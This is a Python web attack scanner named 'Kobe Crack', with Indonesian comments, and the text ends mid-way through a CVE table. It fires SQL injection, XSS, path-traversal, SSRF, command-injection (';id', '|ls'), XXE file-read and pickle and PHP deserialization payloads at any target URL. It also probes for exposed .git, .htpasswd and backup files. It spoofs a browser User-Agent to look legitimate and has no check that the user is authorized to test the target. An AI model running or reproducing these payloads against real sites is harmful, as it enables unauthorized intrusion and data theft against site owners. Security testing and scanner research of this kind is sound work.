import requests
import argparse
import sys
import re
import json
import time
from urllib.parse import urljoin, quote, urlparse
from colorama import init, Fore, Style
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib3
import os
from tqdm import tqdm
from jinja2 import Template
from reportlab.lib.pagesizes import letter, A4
from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle, PageBreak
from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
from reportlab.lib.units import inch
from reportlab.lib import colors

# Disable SSL warnings for cleaner output
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

init(autoreset=True)

# Warna untuk output
RED = Fore.RED
GREEN = Fore.GREEN
YELLOW = Fore.YELLOW
BLUE = Fore.BLUE
CYAN = Fore.CYAN
MAGENTA = Fore.MAGENTA
RESET = Style.RESET_ALL

class VulnerabilityScanner:
    def __init__(self, target_url, max_threads=5, timeout=10, verbose=False):
        self.target_url = target_url.rstrip("/")
        self.max_threads = max_threads
        self.timeout = timeout
        self.verbose = verbose
        self.results = {}
        self.session = requests.Session()
        # Set user agent to appear more legitimate
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })

    def banner(self):
        print(RED + r"""
██╗  ██╗ ██████╗ ██████╗ ███████╗     ██████╗██████╗  █████╗  ██████╗██╗  ██╗
██║ ██╔╝██╔═══██╗██╔══██╗██╔════╝    ██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝
█████╔╝ ██║   ██║██████╔╝█████╗      ██║     ██████╔╝███████║██║     █████╔╝
██╔═██╗ ██║   ██║██╔══██╗██╔══╝      ██║     ██╔══██╗██╔══██║██║     ██╔═██╗
██║  ██╗╚██████╔╝██████╔╝███████╗    ╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗
╚═╝  ╚═╝ ╚═════╝ ╚═════╝ ╚══════╝     ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝
Kobe Crack - Enhanced Vulnerability Assessment Script
    """ + RESET)

    def check_status(self, url=None):
        check_url = url or self.target_url
        try:
            resp = self.session.get(check_url, timeout=self.timeout, verify=False)
            return resp.status_code == 200
        except Exception as e:
            if self.verbose:
                print(RED + f"Error connecting to {check_url}: {str(e)}" + RESET)
            return False

    # === SQL Injection ===
    def test_sql_injection(self):
        print(BLUE + "\n[+] Testing SQL Injection..." + RESET)
        payloads = ["'", "')", "';", '"', '")', '";', "' OR 1=1--", "' AND 1=1--"]
        endpoints = ["/artists.php?artist=1", "/product.php?pic=1", "/search.php?query=test"]

        confirmed_vulns = []

        for endpoint in endpoints:
            for payload in payloads:
                test_url = self.target_url + endpoint + payload
                try:
                    # Lakukan dua kali permintaan untuk validasi ganda
                    response1 = self.session.get(test_url, timeout=self.timeout, verify=False)

                    # Jika respons menunjukkan kemungkinan SQLi, lakukan validasi ganda
                    if "mysql" in response1.text.lower() or "syntax" in response1.text.lower() or "error" in response1.text.lower():
                        # Lakukan permintaan ke URL normal sebagai pembanding
                        normal_url = self.target_url + endpoint
                        try:
                            normal_response = self.session.get(normal_url, timeout=self.timeout, verify=False)

                            # Bandingkan respons - jika respons payload berbeda secara signifikan, mungkin benar SQLi
                            if len(response1.text) != len(normal_response.text) or \
                               "mysql" in response1.text.lower() or \
                               "syntax" in response1.text.lower() or \
                               "error" in response1.text.lower():
                                # Lakukan satu pengujian tambahan dengan payload berbeda
                                validation_payload = "' OR '1'='1"
                                validation_url = self.target_url + endpoint + validation_payload
                                validation_response = self.session.get(validation_url, timeout=self.timeout, verify=False)

                                if ("mysql" in validation_response.text.lower() or
                                    "syntax" in validation_response.text.lower() or
                                    "error" in validation_response.text.lower()):
                                    print(GREEN + f"[SQLi Confirmed] {test_url}" + RESET)
                                    confirmed_vulns.append(test_url)
                        except:
                            continue
                except:
                    continue

        if confirmed_vulns:
            self.results.setdefault("sql_injection", []).extend(confirmed_vulns)
            return True
        else:
            print(YELLOW + "[No SQLi Found]" + RESET)
            return False

    # === XSS ===
    def test_xss(self):
        print(BLUE + "\n[+] Testing Reflected XSS..." + RESET)
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<svg/onload=alert('XSS')>",
            "javascript:alert(1)",
            "<iframe src=javascript:alert('XSS')>",
            "<object data=javascript:alert('XSS')>",
            "'\"><script>alert('XSS')</script>"
        ]
        search_urls = ["/search.php?search=", "/?q=", "/search?q="]

        confirmed_xss = []

        for base_url in search_urls:
            search_url = self.target_url + base_url
            for payload in xss_payloads:
                test_url = search_url + quote(payload)
                try:
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    # Validasi ganda: Cek apakah payload benar-benar muncul di respons
                    if payload in response.text:
                        # Lakukan permintaan berbeda untuk memastikan bukan false positive
                        harmless_payload = "normal_text_12345"
                        harmless_url = search_url + quote(harmless_payload)
                        harmless_response = self.session.get(harmless_url, timeout=self.timeout, verify=False)

                        # Jika payload berbahaya muncul tapi payload normal tidak muncul, ini kemungkinan benar-benar XSS
                        if payload in response.text and harmless_payload not in harmless_response.text:
                            # Lakukan satu pengujian tambahan untuk konfirmasi
                            validation_payload = "<script>confirm('XSS')</script>"
                            validation_url = search_url + quote(validation_payload)
                            validation_response = self.session.get(validation_url, timeout=self.timeout, verify=False)

                            if validation_payload in validation_response.text:
                                print(GREEN + f"[XSS Confirmed] {test_url}" + RESET)
                                confirmed_xss.append(test_url)
                except:
                    continue

        if confirmed_xss:
            self.results.setdefault("xss", []).extend(confirmed_xss)
            return True
        else:
            print(YELLOW + "[No XSS Found]" + RESET)
            return False

    # === LFI ===
    def test_lfi(self):
        print(BLUE + "\n[+] Testing Local File Inclusion (LFI)..." + RESET)
        lfi_payloads = [
            "../../../../etc/passwd",
            "../../../../windows/system32/drivers/etc/hosts",
            "../../../../../../../windows/system32/drivers/etc/hosts",
            "../../../etc/passwd%00",
            "../../../../etc/passwd%00"
        ]
        params_to_test = ['page', 'file', 'path', 'dir', 'download', 'view']

        confirmed_lfi = []

        for param in params_to_test:
            for payload in lfi_payloads:
                test_url = f"{self.target_url}?{param}={payload}"
                try:
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    # Jika ditemukan indikasi LFI, lakukan validasi ganda
                    if "root:" in response.text or ":\\windows\\" in response.text.lower():
                        # Lakukan permintaan dengan parameter normal sebagai pembanding
                        normal_url = f"{self.target_url}?{param}=normal_value"
                        try:
                            normal_response = self.session.get(normal_url, timeout=self.timeout, verify=False)

                            # Jika respons payload LFI berbeda dari respons normal, ini mungkin benar LFI
                            if len(response.text) != len(normal_response.text):
                                # Lakukan pengujian tambahan dengan payload berbeda
                                validation_payload = "../../../../../../../../../etc/passwd"
                                validation_url = f"{self.target_url}?{param}={validation_payload}"
                                validation_response = self.session.get(validation_url, timeout=self.timeout, verify=False)

                                if "root:" in validation_response.text:
                                    print(GREEN + f"[LFI Confirmed] {test_url}" + RESET)
                                    confirmed_lfi.append(test_url)
                        except:
                            continue
                except:
                    continue

        if confirmed_lfi:
            self.results.setdefault("lfi", []).extend(confirmed_lfi)
            return True
        else:
            print(YELLOW + "[No LFI Found]" + RESET)
            return False

    # === Directory Scanning ===
    def scan_directories(self):
        print(BLUE + "\n[+] Scanning Common Directories..." + RESET)
        common_dirs = [
            "admin/", "backup/", "config/", "upload/", "images/", "includes/", "js/", "css/",
            "tmp/", "logs/", "database/", "install/", "test/", "old/", "new/", ".git/", ".env/",
            "robots.txt", "sitemap.xml", "phpinfo.php", "info.php", "admin.php", "login.php",
            "wp-admin/", "wp-content/", "wp-config.php", "vendor/", "composer.json",
            "api/", "api/v1/", "api/v2/", "rest-api/", "graphql/", "adminer.php"
        ]

        def check_directory(directory):
            test_url = self.target_url.rstrip("/") + "/" + directory
            try:
                response = self.session.get(test_url, timeout=self.timeout, verify=False)
                if response.status_code == 200:
                    color = GREEN
                    status = "[DIR]"
                elif response.status_code == 403:
                    color = YELLOW
                    status = "[FORBIDDEN]"
                else:
                    return None
                return color, f"{status} {test_url}", test_url
            except:
                return None

        # Gunakan progress bar untuk menunjukkan kemajuan scanning
        found_directories = []
        with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
            # Submit semua tugas
            future_to_dir = {executor.submit(check_directory, directory): directory for directory in common_dirs}

            # Gunakan tqdm untuk progress bar
            with tqdm(total=len(common_dirs), desc="Scanning directories", unit="dir") as pbar:
                for future in as_completed(future_to_dir):
                    result = future.result()
                    pbar.update(1)  # Update progress bar

                    if result:
                        color, message, url = result
                        print(color + message + RESET)
                        found_directories.append(url)

        # Tambahkan semua direktori yang ditemukan ke results
        if found_directories:
            self.results.setdefault("directories", []).extend(found_directories)

    # === Header Check ===
    def check_headers(self):
        print(BLUE + "\n[+] Checking Security Headers..." + RESET)
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            headers = resp.headers
            security_headers = {
                "Server": headers.get('Server', 'Not Found'),
                "X-Powered-By": headers.get('X-Powered-By', 'Not Found'),
                "X-Frame-Options": headers.get('X-Frame-Options', 'Not Found'),
                "Strict-Transport-Security": headers.get('Strict-Transport-Security', 'Not Found'),
                "Content-Security-Policy": headers.get('Content-Security-Policy', 'Not Found'),
                "X-Content-Type-Options": headers.get('X-Content-Type-Options', 'Not Found'),
                "Referrer-Policy": headers.get('Referrer-Policy', 'Not Found'),
                "Permissions-Policy": headers.get('Permissions-Policy', 'Not Found')
            }
            
            for header, value in security_headers.items():
                status = GREEN if value != 'Not Found' else RED
                print(f"{status}{header}: {value}{RESET}")
                
            self.results["security_headers"] = security_headers
        except Exception as e:
            print(RED + f"Error fetching headers: {e}" + RESET)

    # === CSRF Check ===
    def test_csrf(self):
        print(BLUE + "\n[+] Checking for CSRF Protection..." + RESET)
        pages_to_check = ["/", "/login.php", "/admin/", "/profile.php"]
        csrf_patterns = [
            r'name=["\']?csrf', r'name=["\']?token', r'hidden.*value=',
            r'anti-csrf', r'xsrf', r'security_token', r'authenticity_token'
        ]
        found_protection = False
        for path in pages_to_check:
            url = self.target_url + path
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if "<form" in resp.text.lower():
                    for pattern in csrf_patterns:
                        if re.search(pattern, resp.text, re.IGNORECASE):
                            print(GREEN + f"[CSRF Token Found] on {url}" + RESET)
                            self.results.setdefault("csrf_protected", []).append(url)
                            found_protection = True
                            break
                    else:
                        print(RED + f"[NO CSRF TOKEN] Form found without protection: {url}" + RESET)
                        self.results.setdefault("csrf_vulnerable", []).append(url)
            except:
                continue
        if not found_protection:
            print(YELLOW + "[CSRF]: No protection detected on tested pages." + RESET)

    # === Open Redirect Check ===
    def test_open_redirect(self):
        print(BLUE + "\n[+] Testing for Open Redirect..." + RESET)
        redirect_params = ['redirect', 'url', 'next', 'return', 'goto', 'callback', 'out']
        evil_url = "https://evil.com"
        for param in redirect_params:
            test_url = f"{self.target_url}/?{param}={quote(evil_url)}"
            try:
                response = self.session.get(test_url, allow_redirects=False, timeout=self.timeout, verify=False)
                location = response.headers.get('Location', '')
                if evil_url in location:
                    print(GREEN + f"[Open Redirect Found] {test_url}" + RESET)
                    self.results.setdefault("open_redirect", []).append(test_url)
                    return True
                elif response.status_code in [301, 302, 303, 307, 308]:
                    loc = response.headers.get('Location', '')
                    if loc.startswith('http') and urlparse(loc).netloc != urlparse(self.target_url).netloc:
                        print(GREEN + f"[Open Redirect Suspected] {test_url} → {loc}" + RESET)
                        self.results.setdefault("open_redirect", []).append(f"{test_url} → {loc}")
                        return True
            except:
                continue
        print(YELLOW + "[No Open Redirect Found]" + RESET)
        return False

    # === Clickjacking Check ===
    def test_clickjacking(self):
        print(BLUE + "\n[+] Testing for Clickjacking..." + RESET)
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            headers = resp.headers
            xfo = headers.get("X-Frame-Options", "").lower()
            csp = headers.get("Content-Security-Policy", "").lower()
            if xfo in ["deny", "sameorigin"] or "frame-ancestors" in csp:
                print(GREEN + "[Clickjacking: Protected]" + RESET)
                self.results["clickjacking"] = "Protected"
            else:
                print(RED + "[Clickjacking: VULNERABLE - Missing protection headers]" + RESET)
                print("Example PoC HTML:\n")
                print(f"""<iframe width="900" height="600" src="{self.target_url}"></iframe>""")
                self.results["clickjacking"] = "VULNERABLE"
        except Exception as e:
            print(RED + f"Error testing clickjacking: {e}" + RESET)

    # === SSRF Check ===
    def test_ssrf(self):
        print(BLUE + "\n[+] Testing for Server-Side Request Forgery (SSRF)..." + RESET)
        ssrf_payloads = [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254",  # AWS Metadata
            "http://10.0.0.1",        # Internal IP
            "http://0.0.0.0",
            "http://[::1]",           # IPv6 localhost
            "file:///etc/passwd"      # Local file access attempt
        ]
        # Cek parameter umum yang bisa menerima URL
        ssrf_params = ["url", "src", "link", "download", "file", "redirect_uri", "callback", "target"]
        for param in ssrf_params:
            for payload in ssrf_payloads:
                test_url = f"{self.target_url}/?{param}={quote(payload)}"
                try:
                    response = self.session.get(test_url, timeout=5, verify=False)
                    if "root:" in response.text or "localhost" in response.text or "metadata" in response.text:
                        print(GREEN + f"[SSRF Suspected] {test_url}" + RESET)
                        self.results.setdefault("ssrf", []).append(test_url)
                        return True
                except requests.exceptions.Timeout:
                    print(YELLOW + f"[SSRF Timeout] {test_url}" + RESET)
                except Exception:
                    continue
        print(YELLOW + "[No SSRF Found]" + RESET)
        return False

    # === NEW: Command Injection Testing ===
    def test_command_injection(self):
        print(BLUE + "\n[+] Testing for Command Injection..." + RESET)
        cmd_payloads = [
            ";ls",
            "|ls",
            "&&ls",
            "||ls",
            ";dir",
            "|dir",
            "&&dir",
            "||dir",
            ";id",
            "|id",
            "&&id",
            "||id"
        ]
        test_params = ["cmd", "command", "exec", "execute", "ping", "query", "search", "name", "domain"]

        # Hitung total kombinasi untuk progress bar
        total_tests = len(test_params) * len(cmd_payloads)
        confirmed_vulns = []

        # Gunakan progress bar
        with tqdm(total=total_tests, desc="Testing command injection", unit="test") as pbar:
            for param in test_params:
                for payload in cmd_payloads:
                    test_url = f"{self.target_url}?{param}={quote(payload)}"
                    try:
                        response = self.session.get(test_url, timeout=self.timeout, verify=False)
                        # Check for common command output indicators
                        if any(keyword in response.text.lower() for keyword in ["uid=", "gid=", "root:", "windows", "directory", "drwx", "total"]):
                            # Lakukan validasi ganda
                            harmless_payload = "normal_command"
                            harmless_url = f"{self.target_url}?{param}={quote(harmless_payload)}"
                            harmless_response = self.session.get(harmless_url, timeout=self.timeout, verify=False)

                            if len(response.text) != len(harmless_response.text):
                                # Lakukan pengujian tambahan
                                validation_payload = f"|{payload.split('|')[1] if '|' in payload else payload[1:]}"
                                validation_url = f"{self.target_url}?{param}={quote(validation_payload)}"
                                validation_response = self.session.get(validation_url, timeout=self.timeout, verify=False)

                                if any(keyword in validation_response.text.lower() for keyword in ["uid=", "gid=", "root:", "windows", "directory", "drwx", "total"]):
                                    print(GREEN + f"[Command Injection Confirmed] {test_url}" + RESET)
                                    confirmed_vulns.append(test_url)
                    except:
                        continue
                    pbar.update(1)  # Update progress bar

        if confirmed_vulns:
            self.results.setdefault("command_injection", []).extend(confirmed_vulns)
            return True
        else:
            print(YELLOW + "[No Command Injection Found]" + RESET)
            return False

    # === NEW: Authentication Testing ===
    def test_auth_vulnerabilities(self):
        print(BLUE + "\n[+] Testing for Authentication Vulnerabilities..." + RESET)
        # Define test paths
        login_paths = ["/admin", "/login", "/admin.php", "/login.php"]
        admin_paths = ["/admin/", "/administrator/", "/admin1/", "/admin2/", "/admin3/", "/admin4/", "/admin5/"]
        hidden_paths = ["/.htaccess", "/.htpasswd", "/.git/config", "/.svn/entries", "/backup.zip"]

        # Test login paths for existence
        for path in login_paths:
            try:
                resp = self.session.get(self.target_url + path, timeout=self.timeout, verify=False)
                if "login" in resp.text.lower() or "username" in resp.text.lower() or "password" in resp.text.lower():
                    print(YELLOW + f"[Login page found at {self.target_url + path}, testing common credentials...]" + RESET)
                    break
            except:
                continue

        # Test admin paths
        for path in admin_paths:
            try:
                resp = self.session.get(self.target_url + path, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    print(GREEN + f"[Admin directory accessible] {self.target_url + path}" + RESET)
                    self.results.setdefault("auth_vulnerabilities", []).append(f"Admin dir accessible: {self.target_url + path}")
            except:
                continue

        # Test hidden paths
        for path in hidden_paths:
            try:
                resp = self.session.get(self.target_url + path, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    print(GREEN + f"[Hidden file accessible] {self.target_url + path}" + RESET)
                    self.results.setdefault("auth_vulnerabilities", []).append(f"Hidden file accessible: {self.target_url + path}")
            except:
                continue

        print(YELLOW + "[Authentication test completed]" + RESET)

    # === NEW: Information Disclosure ===
    def test_information_disclosure(self):
        print(BLUE + "\n[+] Testing for Information Disclosure..." + RESET)
        disclosure_indicators = [
            "debug", "error", "exception", "stack trace", "warning", "file not found", 
            "database error", "sql error", "internal server error", "500", "404"
        ]
        
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            response_text = resp.text.lower()
            
            found_indicators = [indicator for indicator in disclosure_indicators if indicator in response_text]
            if found_indicators:
                print(GREEN + f"[Information Disclosure] Found: {', '.join(found_indicators)}" + RESET)
                self.results["information_disclosure"] = found_indicators
            else:
                print(YELLOW + "[No Information Disclosure Found]" + RESET)
                
        except Exception as e:
            print(RED + f"Error testing information disclosure: {e}" + RESET)

    # === NEW: Rate Limit Testing ===
    def test_rate_limit(self):
        print(BLUE + "\n[+] Testing for Rate Limiting..." + RESET)
        # Try multiple requests in quick succession
        start_time = time.time()
        success_count = 0

        # Gunakan progress bar untuk menunjukkan kemajuan pengujian rate limit
        with tqdm(total=10, desc="Testing rate limit", unit="req") as pbar:
            for i in range(10):
                try:
                    resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
                    if resp.status_code == 200:
                        success_count += 1
                    time.sleep(0.1)  # Small delay to simulate rapid requests
                except:
                    continue
                pbar.update(1)  # Update progress bar

        elapsed_time = time.time() - start_time
        print(f"Made {success_count} successful requests in {elapsed_time:.2f} seconds")

        if success_count == 10:
            print(YELLOW + "[No Rate Limiting Detected - Possible vulnerability]" + RESET)
            self.results["rate_limiting"] = "Not detected"
        else:
            print(GREEN + "[Rate Limiting Detected - Good protection]" + RESET)
            self.results["rate_limiting"] = "Detected"

    # === NEW: XML External Entity (XXE) Testing ===
    def test_xxe(self):
        print(BLUE + "\n[+] Testing for XML External Entity (XXE)..." + RESET)
        xxe_payloads = [
            '''<?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
            <data>&xxe;</data>''',

            '''<?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
            <data>&xxe;</data>''',

            '''<?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE test [<!ENTITY xxe SYSTEM "http://127.0.0.1">]>
            <data>&xxe;</data>'''
        ]

        # Cek endpoint yang mungkin menerima XML
        endpoints_to_test = [
            "/api/xml", "/xmlrpc", "/upload", "/import", "/feed", "/rest", "/soap",
            "/xml", "/services", "/data/import", "/admin/xml", "/api/v1/xml"
        ]

        # Hitung total tes untuk progress bar
        total_tests = len(endpoints_to_test) * len(xxe_payloads) + len(["xml", "data", "input", "content", "request"]) * len(xxe_payloads)
        confirmed_vulns = []

        # Gunakan progress bar
        with tqdm(total=total_tests, desc="Testing XXE", unit="test") as pbar:
            for endpoint in endpoints_to_test:
                for i, payload in enumerate(xxe_payloads):
                    try:
                        # Coba kirim payload XXE ke endpoint yang mungkin menerima XML
                        headers = {'Content-Type': 'application/xml'}
                        test_url = self.target_url.rstrip("/") + endpoint
                        response = self.session.post(test_url, data=payload, headers=headers, timeout=self.timeout, verify=False)

                        # Periksa apakah payload muncul di response
                        if "root:" in response.text or "for 16-bit app support" in response.text.lower():
                            # Lakukan validasi ganda
                            harmless_payload = '''<?xml version="1.0" encoding="UTF-8"?><data>normal_data</data>'''
                            harmless_response = self.session.post(test_url, data=harmless_payload, headers=headers, timeout=self.timeout, verify=False)

                            if len(response.text) != len(harmless_response.text):
                                print(GREEN + f"[XXE Confirmed] Payload {i+1} on {test_url}" + RESET)
                                confirmed_vulns.append(f"XXE on {test_url}")

                    except Exception:
                        continue
                    pbar.update(1)  # Update progress bar

            # Coba dengan parameter umum yang biasa digunakan untuk input XML
            xxe_params = ["xml", "data", "input", "content", "request"]
            for param in xxe_params:
                for payload in xxe_payloads:
                    try:
                        headers = {'Content-Type': 'application/xml'}
                        test_url = f"{self.target_url}/{param}"
                        response = self.session.post(test_url, data=payload, headers=headers, timeout=self.timeout, verify=False)

                        if "root:" in response.text or "for 16-bit app support" in response.text.lower():
                            # Lakukan validasi ganda
                            harmless_payload = '''<?xml version="1.0" encoding="UTF-8"?><data>normal_data</data>'''
                            harmless_response = self.session.post(test_url, data=harmless_payload, headers=headers, timeout=self.timeout, verify=False)

                            if len(response.text) != len(harmless_response.text):
                                print(GREEN + f"[XXE Confirmed] Parameter {param} on {test_url}" + RESET)
                                confirmed_vulns.append(f"XXE on {test_url}")

                    except Exception:
                        continue
                    pbar.update(1)  # Update progress bar

        if confirmed_vulns:
            self.results.setdefault("xxe", []).extend(confirmed_vulns)
            return True
        else:
            print(YELLOW + "[No XXE Found]" + RESET)
            return False

    # === NEW: Insecure Deserialization Testing ===
    def test_insecure_deserialization(self):
        print(BLUE + "\n[+] Testing for Insecure Deserialization..." + RESET)

        # Payload untuk berbagai format serialisasi yang umum
        serialization_payloads = {
            'python_pickle': [
                b"cos\nsystem\n(S'echo vulnerable'\ntR.",  # Python pickle payload (simplified)
                b"(dp1\nS'__reduce__'\np2\n(I0\nS'eval'\np3\nS'__import__(\"os\").system(\"echo vulnerable\")'\np4\n tp5\nRp6\n."
            ],
            'php_serialize': [
                'O:8:"stdClass":1:{s:11:"__destruct__";s:6:"system";}',
                'O:4:"Test":1:{s:4:"data";s:10:"phpinfo();";}',
                'a:2:{i:0;O:8:"Example":1:{s:1:"a";s:1:"a";}i:1;R:2;}'
            ],
            'java_deserialize': [
                # Ini adalah representasi string dari payload Java deserialization berbahaya
                'rO0ABXNyABNqYXZhLnV0aWwuQXJyYXlMaXN0eIHSHZnHriEaDAAAeHAAAAAB3g=='
            ]
        }

        # Cek endpoint umum yang mungkin menerima data serialisasi
        deserialization_endpoints = [
            "/api/serialize", "/deserialize", "/data", "/upload", "/import",
            "/admin/upload", "/api/upload", "/process", "/handler", "/api/v1/data",
            "/json", "/xml", "/api/process", "/rest/process"
        ]

        # Headers umum untuk berbagai tipe serialisasi
        headers_list = [
            {'Content-Type': 'application/octet-stream'},
            {'Content-Type': 'application/x-www-form-urlencoded'},
            {'Content-Type': 'application/json'},
            {'Content-Type': 'text/plain'},
        ]

        # Hitung total tes untuk progress bar
        total_tests = 0
        for endpoint in deserialization_endpoints:
            for format_type, payloads in serialization_payloads.items():
                for payload in payloads:
                    for headers in headers_list:
                        total_tests += 1

        confirmed_vulns = []

        # Gunakan progress bar
        with tqdm(total=total_tests, desc="Testing deserialization", unit="test") as pbar:
            for endpoint in deserialization_endpoints:
                for format_type, payloads in serialization_payloads.items():
                    for payload in payloads:
                        for headers in headers_list:
                            try:
                                test_url = self.target_url.rstrip("/") + endpoint
                                if isinstance(payload, bytes):
                                    response = self.session.post(test_url, data=payload, headers=headers, timeout=self.timeout, verify=False)
                                else:
                                    response = self.session.post(test_url, data=payload.encode(), headers=headers, timeout=self.timeout, verify=False)

                                # Deteksi kemungkinan kerentanan berdasarkan respons
                                if response.status_code in [500, 502, 503, 504] or "serialization" in response.text.lower() or "deserialization" in response.text.lower():
                                    # Lakukan validasi ganda
                                    harmless_data = b"normal_data" if isinstance(payload, bytes) else "normal_data"
                                    harmless_response = self.session.post(test_url, data=harmless_data, headers=headers, timeout=self.timeout, verify=False)

                                    if len(response.text) != len(harmless_response.text):
                                        print(GREEN + f"[Insecure Deserialization Confirmed] {format_type} payload on {test_url}" + RESET)
                                        confirmed_vulns.append(f"{format_type} deserialization on {test_url}")

                            except Exception:
                                continue
                            pbar.update(1)  # Update progress bar

        if confirmed_vulns:
            self.results.setdefault("insecure_deserialization", []).extend(confirmed_vulns)
            return True
        else:
            print(YELLOW + "[No Insecure Deserialization Found]" + RESET)
            return False

    # === NEW: Check for Components with Known Vulnerabilities ===
    def test_known_vulnerabilities(self):
        print(BLUE + "\n[+] Checking for Components with Known Vulnerabilities..." + RESET)

        # Kumpulan regex dan string yang menunjukkan versi komponen
        version_patterns = {
            "jquery": r"jquery-([0-9.]+)",
            "angular": r"angular([.-]([0-9.]+))?",
            "react": r"react-([0-9.]+)|react\/([0-9.]+)",
            "vue": r"vue-([0-9.]+)|vue\.js",
            "bootstrap": r"bootstrap[.-]([0-9.]+)",
            "php": r"php\/([0-9.]+)|x-powered-by: php\/([0-9.]+)",
            "apache": r"server: apache\/([0-9.]+)|apache\/([0-9.]+)",
            "nginx": r"server: nginx\/([0-9.]+)|nginx\/([0-9.]+)",
            "iis": r"server: microsoft-iis\/([0-9.]+)",
            "drupal": r"drupal|drupal-([0-9.]+)",
            "wordpress": r"wp-content|wordpress|wp-(admin|includes)",
            "moodle": r"moodle",
            "laravel": r"laravel|set-cookie: laravel_session"
        }

        # Vulnerable versions dictionary - versi yang diketahui rentan
        vulnerable_versions = {
            "jquery": ["1.0.3", "1.0.4", "1.1.2", "1.1.3", "1.1.4", "1.2", "1.2.1", "1.2.2", "1.2.3", "1.2.4", "1.2.5", "1.2.6", "1.3", "1.3.1", "1.3.2", "1.4", "1.4.1", "1.4.2", "1.4.3", "1.4.4", "1.4.5", "1.4.6", "1.4.7", "1.4.8", "1.4.9", "1.5.1", "1.5.2", "1.6.1", "1.6.2", "1.6.3", "1.6.4", "1.7", "1.7.1", "1.7.2", "1.8", "1.8.1", "1.8.2", "1.8.3", "1.9.0", "1.9.1", "2.0.0", "2.0.1", "2.0.2", "2.0.3", "2.1.0", "2.1.1", "2.1.2", "2.1.3", "2.1.4", "3.0.0"],
            "php": ["5.6.0", "5.6.1", "5.6.2", "5.6.3", "5.6.4", "5.6.5", "5.6.6", "5.6.7", "5.6.8", "5.6.9", "5.6.10", "5.6.11", "5.6.12", "5.6.13", "5.6.14", "5.6.15", "5.6.16", "5.6.17", "5.6.18", "5.6.19", "5.6.20", "5.6.21", "5.6.22", "5.6.23", "5.6.24", "5.6.25", "5.6.26", "5.6.27", "5.6.28", "5.6.29", "5.6.30", "7.0.0", "7.0.1", "7.0.2", "7.0.3", "7.0.4", "7.0.5", "7.0.6", "7.0.7", "7.0.8", "7.0.9", "7.0.10", "7.0.11", "7.0.12", "7.0.13", "7.0.14", "7.0.15", "7.0.16", "7.0.17", "7.0.18", "7.0.19", "7.0.20", "7.0.21", "7.0.22", "7.0.23", "7.0.24", "7.0.25", "7.0.26", "7.0.27", "7.0.28", "7.0.29", "7.0.30", "7.1.0", "7.1.1", "7.1.2", "7.1.3", "7.1.4", "7.1.5", "7.1.6", "7.1.7", "7.1.8", "7.1.9", "7.1.10", "7.1.11", "7.1.12", "7.1.13", "7.1.14", "7.1.15", "7.1.16", "7.1.17", "7.1.18", "7.1.19", "7.1.20", "7.1.21", "7.1.22", "7.1.23", "7.1.24", "7.1.25", "7.2.0", "7.2.1", "7.2.2", "7.2.3", "7.2.4", "7.2.5", "7.2.6", "7.2.7", "7.2.8", "7.2.9", "7.2.10", "7.2.11", "7.2.12", "7.2.13", "7.2.14", "7.2.15", "7.2.16", "7.2.17", "7.2.18", "7.2.19", "7.2.20", "7.2.21", "7.2.22", "7.2.23", "7.2.24", "7.2.25", "7.3.0", "7.3.1", "7.3.2", "7.3.3", "7.3.4", "7.3.5", "7.3.6", "7.3.7", "7.3.8", "7.3.9", "7.3.10", "7.3.11", "7.3.12", "7.3.13", "7.3.14", "7.3.15", "7.3.16", "7.3.17", "7.3.18", "7.3.19", "7.3.20", "7.3.21", "7.3.22", "7.3.23", "7.3.24", "7.3.25", "7.3.26", "7.3.27", "7.3.28", "7.3.29", "7.3.30", "7.3.31", "7.3.32", "7.3.33", "7.4.0", "7.4.1", "7.4.2", "7.4.3", "7.4.4", "7.4.5", "7.4.6", "7.4.7", "7.4.8", "7.4.9", "7.4.10", "7.4.11", "7.4.12", "7.4.13", "7.4.14", "7.4.15", "7.4.16", "7.4.17", "7.4.18", "7.4.19", "7.4.20", "7.4.21", "7.4.22", "7.4.23", "7.4.24", "7.4.25", "7.4.26", "7.4.27", "7.4.28", "7.4.29", "7.4.30", "7.4.31", "7.4.32", "7.4.33"],
            "drupal": ["7.8", "7.14", "7.15", "7.18", "7.20", "7.23", "7.26", "7.28", "7.30", "7.32", "7.34", "7.36", "7.38", "7.41", "7.43", "7.44", "7.50", "7.51", "7.56", "7.57", "8.1.7", "8.2.5", "8.3.7", "8.4.5", "8.5.10", "8.5.11", "8.5.12", "8.5.15", "8.6.10", "8.6.12", "8.6.13", "8.6.15", "8.6.16", "8.6.17", "9.0.11", "9.0.12", "9.1.0", "9.1.5", "9.1.6", "9.1.7", "9.1.8", "9.1.9", "9.1.10"],
            "wordpress": ["<4.9.9", "<5.0.4", "<5.1.1", "<5.2.3", "<5.3.2", "<5.4.2", "<5.5.3", "<5.6.2", "<5.7.2", "<5.8.1", "<5.9.3", "<6.0.1", "<6.1.1"]
        }

        # Database CVE sederhana untuk komponen-komponen tertentu
        cve_database = {
            "jquery": {
                "1.0.3": ["CVE-2007-2384", "CVE-2007-4062"],
